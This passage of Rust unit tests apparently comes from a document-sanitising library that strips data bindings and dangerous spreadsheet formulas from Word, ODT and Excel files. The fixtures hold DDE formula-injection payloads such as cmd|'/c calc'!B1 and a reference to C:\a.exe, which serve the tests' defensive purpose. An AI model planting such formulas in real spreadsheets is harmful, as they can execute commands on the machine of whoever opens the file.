    let document = r#"<w:document xmlns:w="w"><w:body><w:sdt><w:sdtPr><w:alias w:val="Title"/><w:dataBinding w:xpath="/a:coreProperties[1]/b:title[1]" w:storeItemID="{6C3C8BC8-F283-45AE-878A-BAB7291924A1}"/><w:text/></w:sdtPr><w:sdtContent><w:r><w:t>Annual Report</w:t></w:r></w:sdtContent></w:sdt></w:body></w:document>"#;
    let parts = [("word/document.xml", document)];
    let kind = "document/office/word";
    let after = rebuilt_part(&parts, kind, "a.docx", "word/document.xml");
    assert!(
        after.contains("Annual Report") && after.contains("w:sdtPr"),
        "{after}"
    );
    assert!(!after.contains("dataBinding"), "{after}");

    let content = r#"<office:document-content xmlns:office="o" xmlns:text="t" xmlns:svg="s"><office:body><office:text><text:p><text:title>Annual <text:s/>Report</text:title> by <text:author-name text:fixed="false">A. Citizen</text:author-name>, page <text:page-number>1</text:page-number></text:p><svg:title>Alt text</svg:title></office:text></office:body></office:document-content>"#;
    let odt = make_zip(&[
        ("mimetype", b"application/vnd.oasis.opendocument.text"),
        ("content.xml", content.as_bytes()),
    ]);
    let policy = CdrPolicy::preset_default();
    let (report, out) = protect_bytes(&odt, "document/odt/text", "a.odt", &policy);
    let out = out.unwrap_or_else(|| panic!("{:?}", report.issue_items));
    let mut zip = zip::ZipArchive::new(Cursor::new(out)).unwrap();
    let mut after = String::new();
    std::io::Read::read_to_string(&mut zip.by_name("content.xml").unwrap(), &mut after).unwrap();
    let shown = "<text:p>Annual <text:s/>Report by A. Citizen, page <text:page-number>1</text:page-number></text:p>";
    assert!(after.contains(shown), "{after}");
    assert!(after.contains("<svg:title>Alt text</svg:title>"), "{after}");
}

#[test]
fn nothing_is_left_of_a_dangerous_formula_and_the_sheet_stays_valid() {
    let sheet = r#"<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row><c r="A1"><f t="shared" ref="A1:A3" si="4">cmd|'/c calc'!B1</f><v>1</v></c><c r="A2"><f t="shared" si="4"/><v>2</v></c><c r="A3"><f t="shared" si="4"></f><v>3</v></c><c r="A4"><f t="shared" si="5"/><v>4</v></c></row></sheetData><conditionalFormatting sqref="A1"><cfRule type="expression" priority="1"><formula>cmd|'/c calc'!B1</formula></cfRule><cfRule type="expression" priority="2"><formula>A1&gt;1</formula></cfRule></conditionalFormatting><dataValidations><dataValidation type="list" sqref="B1"><formula1>"yes|no,maybe"</formula1></dataValidation></dataValidations></worksheet>"#;
    let table = r#"<table xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><tableColumns><tableColumn id="1" name="a"><calculatedColumnFormula>cmd|'/c calc'!B1</calculatedColumnFormula></tableColumn></tableColumns></table>"#;
    let parts = [
        ("xl/workbook.xml", "<workbook/>"),
        ("xl/worksheets/sheet1.xml", sheet),
        ("xl/tables/table1.xml", table),
    ];
    let kind = "document/office/excel";
    let after = rebuilt_part(&parts, kind, "a.xlsx", "xl/worksheets/sheet1.xml");
    for kept in [
        r#"<c r="A1"><v>1</v></c><c r="A2"><v>2</v></c><c r="A3"><v>3</v></c>"#,
        r#"<c r="A4"><f t="shared" si="5"/><v>4</v></c>"#,
        "<formula>0</formula>",
        "<formula>A1&gt;1</formula>",
        "yes|no,maybe",
    ] {
        assert!(after.contains(kept), "{kept}: {after}");
    }
    assert!(!after.contains("calc"), "{after}");
    let after = rebuilt_part(&parts, kind, "a.xlsx", "xl/tables/table1.xml");
    assert!(after.contains("Formula>0</"), "{after}");
}

#[test]
fn a_bar_in_a_text_or_a_sheet_name_does_not_make_a_formula_dangerous() {
    let formulas = [
        ("A1&amp;\" | \"&amp;B1", true),
        ("'Q1|Q2'!A1+1", true),
        ("\"say \"\"a|b\"\"\"&amp;A1", true),
        ("cmd|' /C calc'!A0", false),
        ("'C:\\a.exe'|topic!item", false),
        ("\"a\"&amp;cmd|x!y", false),
    ];
    let cells: String = formulas
        .iter()
        .map(|(formula, _)| format!("<c><f>{formula}</f><v>1</v></c>"))
        .collect();
    let sheet = format!("<worksheet xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\"><sheetData><row>{cells}</row></sheetData></worksheet>");
    let parts = [
        ("xl/workbook.xml", "<workbook/>"),
        ("xl/worksheets/sheet1.xml", &sheet),
    ];
    let kind = "document/office/excel";
    let after = rebuilt_part(&parts, kind, "a.xlsx", "xl/worksheets/sheet1.xml");
    let after = after.replace("&quot;", "\"").replace("&apos;", "'");
    for (formula, stays) in formulas {
        let written = after.contains(&format!("<f>{formula}</f>"));
        assert_eq!(written, stays, "{formula}: {after}");
    }
}
